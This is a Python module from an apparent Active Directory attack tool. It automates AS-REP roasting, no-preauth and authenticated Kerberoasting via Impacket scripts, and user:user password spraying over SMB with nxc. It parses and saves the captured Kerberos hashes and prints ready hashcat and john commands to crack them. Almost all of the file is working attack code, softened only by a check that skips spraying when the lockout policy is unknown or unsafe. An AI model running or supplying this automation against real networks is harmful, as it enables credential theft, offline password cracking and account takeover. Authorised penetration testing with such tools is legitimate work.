#!/usr/bin/env python3
"""
Attack modules for ADE - password spraying, AS-REP roasting, Kerberoasting.
"""

import subprocess
import os
import shlex
import re
from termcolor import colored

from . import config
from .config import SECTION_ART, USERS_FILE, ensure_output_parent, get_output_path
from .utils import print_status, print_header, run_command
from .policy import get_password_policy, line_matches


def _get_np_users_args(domain: str, target: str, users_file: str, kerberos: bool = False):
    """Build a safe argv list for GetNPUsers.py."""
    cmd = ["GetNPUsers.py", f"{domain}/", "-no-pass"]
    if kerberos:
        cmd.append("-k")
    cmd.extend(["-usersfile", users_file, "-dc-ip", target])
    return cmd


def _extract_asrep_roastable_users(output: str) -> list:
    """Extract unique usernames from GetNPUsers.py AS-REP hash output."""
    if not output:
        return []

    users = []
    seen = set()
    for match in re.finditer(r"^\$krb5asrep\$(?:\d+\$)?([^@:\r\n]+?)@[^:\s]+:", output, re.MULTILINE | re.IGNORECASE):
        username = match.group(1).strip()
        key = username.lower()
        if key in seen:
            continue
        seen.add(key)
        users.append(username)
    return users


def _get_user_spns_no_preauth_args(domain: str, fqdn: str, users_file: str, roastable_user: str):
    """Build a safe argv list for no-preauth GetUserSPNs.py requests."""
    return [
        "GetUserSPNs.py",
        "-no-preauth",
        roastable_user,
        "-usersfile",
        users_file,
        "-dc-host",
        fqdn,
        f"{domain}/",
    ]


def request_spns_with_asrep_roastable_users(output: str, domain: str, fqdn: str, users_file: str) -> int:
    """
    Use AS-REP roastable users to request SPN TGS hashes without credentials.

    GetUserSPNs.py supports a -no-preauth mode where one no-preauth account can
    request service tickets for users/SPNs listed in -usersfile.
    """
    roastable_users = _extract_asrep_roastable_users(output)
    if not roastable_users:
        return 0

    if not fqdn:
        print_status("[!] Skipping no-auth SPN requests: missing FQDN for -dc-host.")
        return 0

    combined_output = []
    for roastable_user in roastable_users:
        spn_output, _ = run_command(
            _get_user_spns_no_preauth_args(domain, fqdn, users_file, roastable_user),
            f"Request SPNs without authentication using AS-REP roastable account {roastable_user}",
            capture_output=True,
            timeout=60,
        )
        if spn_output:
            combined_output.append(spn_output)

    if not combined_output:
        return 0

    return save_kerberoast_hashes(
        "\n".join(combined_output),
        hash_type="no-auth Kerberoast",
    )


def save_hashes(output, pattern, filename, hashcat_mode, hash_type):
    """
    Parse hashes from tool output, save to file, print crack commands.
    
    Args:
        output: Raw tool output to search for hashes
        pattern: Regex pattern to match hash lines
        filename: Basename for the hash file (routed through output dir)
        hashcat_mode: Hashcat mode number (e.g., 18200, 13100)
        hash_type: Human-readable hash type for status messages
    
    Returns:
        int: Number of hashes found and saved
    """
    if not output:
        return 0

    hashes = re.findall(pattern, output, re.MULTILINE)
    if not hashes:
        return 0

    path = get_output_path(filename)
    try:
        ensure_output_parent(path)
        existing_hashes = []
        if os.path.exists(path):
            with open(path, "r", encoding="utf-8") as f:
                existing_hashes = [line.strip() for line in f if line.strip()]
        merged_hashes = list(dict.fromkeys(existing_hashes + hashes))
        with open(path, "w", encoding="utf-8") as f:
            f.write("\n".join(merged_hashes) + "\n")
        print_status(f"\n[+] Saved {len(hashes)} {hash_type} hash(es) to {path}")
        print(colored(f"    {shlex.join(['hashcat', '-m', str(hashcat_mode), path, '<wordlist>'])}", "yellow"))
        print(colored(f"    {shlex.join(['john', '--wordlist=<wordlist>', path])}", "yellow"))
    except Exception as e:
        print_status(f"[-] Failed to save hashes to {path}: {e}")

    return len(hashes)



def save_kerberoast_hashes(output: str, hash_type: str = "Kerberoast") -> int:
    """Split TGS hashes by encryption type and emit matching crack guidance."""
    hash_types = (
        (23, "kerberoast_hashes.txt", 13100, "RC4"),
        (17, "kerberoast_aes128_hashes.txt", 19600, "AES128"),
        (18, "kerberoast_aes256_hashes.txt", 19700, "AES256"),
    )
    total = 0
    for etype, filename, mode, label in hash_types:
        total += save_hashes(
            output,
            rf"(\$krb5tgs\${etype}\$.+)$",
            filename,
            mode,
            f"{hash_type} {label}",
        )
    return total


def try_user_file(
    file_path: str,
    target: str,
    note: str = "Try user:user",
    timeout: int = 30,
    policy: dict = None
) -> None:
    """
    Perform user:user password spray attack using usernames from a file.
    
    Args:
        file_path: Path to file containing usernames (one per line)
        target: Target IP address
        note: Description of the spray attempt (for logging)
        timeout: Timeout in seconds for each authentication attempt
        policy: Password policy dict from get_password_policy() (optional)
                If provided and lockout_threshold <= 3, spraying is skipped for safety
    """
    if not os.path.exists(file_path):
        print_status(f"\n\n[INFO] Username file '{file_path}' not found; skipping {note}.")
        return

    # Unknown or dangerous policy data must fail closed.
    if policy is None or not policy.get("safe_to_spray", False):
        lockout_threshold = policy.get("lockout_threshold") if policy else None
        threshold = (
            f"dangerous lockout threshold ({lockout_threshold})"
            if lockout_threshold is not None
            else "unknown lockout policy"
        )
        print_status(colored(f"\n[!!!] SKIPPING password spray due to {threshold}!", "red"))
        print_status(colored("[!!!] Risk of locking out user accounts is too high.", "red"))
        return

    print_status(f"\n\n[*] Starting {note} (Checking {file_path})...")
    if config.DEBUG:
        print(colored(f"$ nxc smb {target} -u <user> -p <user> --continue-on-success", "white"))

    attempted_principals = set()
    with open(file_path, "r", encoding="utf-8") as fh:
        for raw in fh:
            user = raw.strip()
            if not user:
                continue
            principal = user.casefold()
            if principal in attempted_principals:
                continue
            attempted_principals.add(principal)

            cmd = ["nxc", "smb", target, "-u", user, "-p", user, "--continue-on-success"]
            try:
                proc = subprocess.run(
                    cmd,
                    stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT,
                    text=True,
                    timeout=timeout,
                )
                output = proc.stdout or ""
            except subprocess.TimeoutExpired:
                print_status(f"[-] {user}:{user} -> timeout after {timeout}s")
                continue
            except Exception as e:
                print_status(f"[-] {user}:{user} -> exception: {e}")
                continue

            # print any line that matches our patterns (print the line exactly)
            for line in output.splitlines():
                if line and line_matches(line):
                    print_status(line)

    print_status("\n[+] User:user spray finished.")


def user_spraying(
    r: str,
    d: str | None,
    f: str = None,
    u: str = None,
    p: str = None,
    k: bool = False,
    cred_status: str = None
) -> bool:
    """
    Perform AS-REP roasting and user:user password spraying.
    
    Args:
        r: Target IP address
        d: Domain name (e.g., CORP.LOCAL), or None when only spraying users
        f: Fully qualified domain name of DC
        u: Username (None if no credentials provided)
        p: Password (None if no credentials provided)
        k: Boolean indicating if Kerberos authentication is enabled
        cred_status: Credential validation status from verify_credentials()
    """
    print_header(SECTION_ART["user_spraying"])

    users_file = get_output_path(USERS_FILE)

    # If creds provided, use the cred_status passed from main()
    if u and p:
        if cred_status is None:
            # fallback if main didn't verify: run lightweight verification (existing behavior)
            verify_cmd = ["nxc", "smb", r, "-u", u, "-p", p, "--shares"]
            out, verify_return_code = run_command(verify_cmd, "Verify provided credentials (light SMB check)", capture_output=True)
            if verify_return_code != 0:
                return False
            if out and re.search(r'STATUS_LOGON_FAILURE', out, re.IGNORECASE):
                print_status(colored("\n[-] Provided credentials appear invalid (STATUS_LOGON_FAILURE).", "red"))
                print_status(colored("[-] Skipping GetNPUsers.py and Kerberos AS-REP checks due to invalid credentials.", "red"))
                return False
            if out and re.search(r'\[\+\]|Authenticated', out, re.IGNORECASE):
                cred_status = "ok"
            else:
                cred_status = "ambiguous"

        # Now react to the known cred_status (do not re-run the check)
        if cred_status == "bad":
            print_status(colored("\n[-] Provided credentials invalid — skipping AS-REP checks.", "red"))
            return
        elif cred_status in ("ok", "kerberos", "ambiguous", "not-checked"):
            # Proceed with AS-REP checks
            if os.path.exists(users_file):
                output, return_code = run_command(
                    _get_np_users_args(d, r, users_file, kerberos=k),
                    "Find users with Kerberos pre-auth disabled",
                    capture_output=True,
                    timeout=60,
                )
                if return_code != 0:
                    return False

                # Auto-save AS-REP hashes
                if output:
                    save_hashes(
                        output,
                        r'(\$krb5asrep\$.+)$',
                        "asrep_hashes.txt",
                        18200,
                        "AS-REP"
                    )
                    request_spns_with_asrep_roastable_users(output, d, f, users_file)
            else:
                print_status(f"\n[INFO] '{USERS_FILE}' not found — skipping AS-REP Roasting.")
            
            return True
        print_status(
            colored(
                "\n[!] Supplied credentials were not verified; skipping AS-REP checks "
                "instead of falling through to anonymous password spraying.",
                "yellow",
            )
        )
        return True

    if not d:
        print_status("\n[!] Skipping AS-REP Roasting, as it requires domain discovery.")
        if not os.path.exists(users_file):
            print_status(f"\n[INFO] Username file '{USERS_FILE}' not present — cannot spray.")
            return True
        policy = get_password_policy(r, u, p, k)
        try_user_file(users_file, r, note="Attempt user:user", policy=policy)
        return True

    # No creds -> proceed with spraying (but only if users.txt exists)
    if not os.path.exists(users_file):
        print_status(f"\n[INFO] Username file '{USERS_FILE}' not present — cannot spray.")
        return True

    # Run AS-REP roast check with GetNPUsers.py
    output, return_code = run_command(
        _get_np_users_args(d, r, users_file),
        "Find users with Kerberos pre-auth disabled",
        capture_output=True,
        timeout=60,
    )
    if return_code != 0:
        return False

    # Auto-save AS-REP hashes
    if output:
        save_hashes(
            output,
            r'(\$krb5asrep\$.+)$',
            "asrep_hashes.txt",
            18200,
            "AS-REP"
        )
        request_spns_with_asrep_roastable_users(output, d, f, users_file)

    # Get password policy before spraying to check lockout thresholds
    policy = get_password_policy(r, u, p, k)

    # Try users in users.txt (will check policy for safety)
    try_user_file(users_file, r, note="Attempt user:user", policy=policy)

    return True


def kerberoasting(r: str, f: str, d: str, u: str, p: str, k: bool) -> bool:
    """
    Attempt Kerberoasting attack to extract service account hashes.
    
    Args:
        r: Target IP address
        f: Fully qualified domain name of DC
        d: Domain name
        u: Username
        p: Password
        k: Boolean indicating if Kerberos authentication is enabled
    
    Returns:
        bool: True if NTLM negotiation failed and Kerberos rerun is needed, False otherwise
    """
    print_header(SECTION_ART["kerberoasting"])

    kerberos_auth = ["-k"] if k else []
    dc_host_name = f

    base_cmd = ["GetUserSPNs.py", f"{d}/{u}:{p}", "-request", "-dc-host", dc_host_name] + kerberos_auth

    # Run the command and capture ALL output (stdout + stderr)
    output, return_code = run_command(base_cmd, "Request TGS for service accounts", capture_output=True, timeout=60)

    NTLM_FAILED = "NTLM negotiation failed"
    INVALID_CREDENTIALS = "invalidCredentials"

    if output and (NTLM_FAILED in output or INVALID_CREDENTIALS in output):
        if not k:
            print_status("\n[!] KERBEROS RERUN DETECTED: NTLM negotiation failed.")
            print_status("      Switching entire script to Kerberos authentication for second pass.")
            return "rerun"

    if return_code != 0:
        return "failed"

    if output:
        save_kerberoast_hashes(output)

    return "ok"
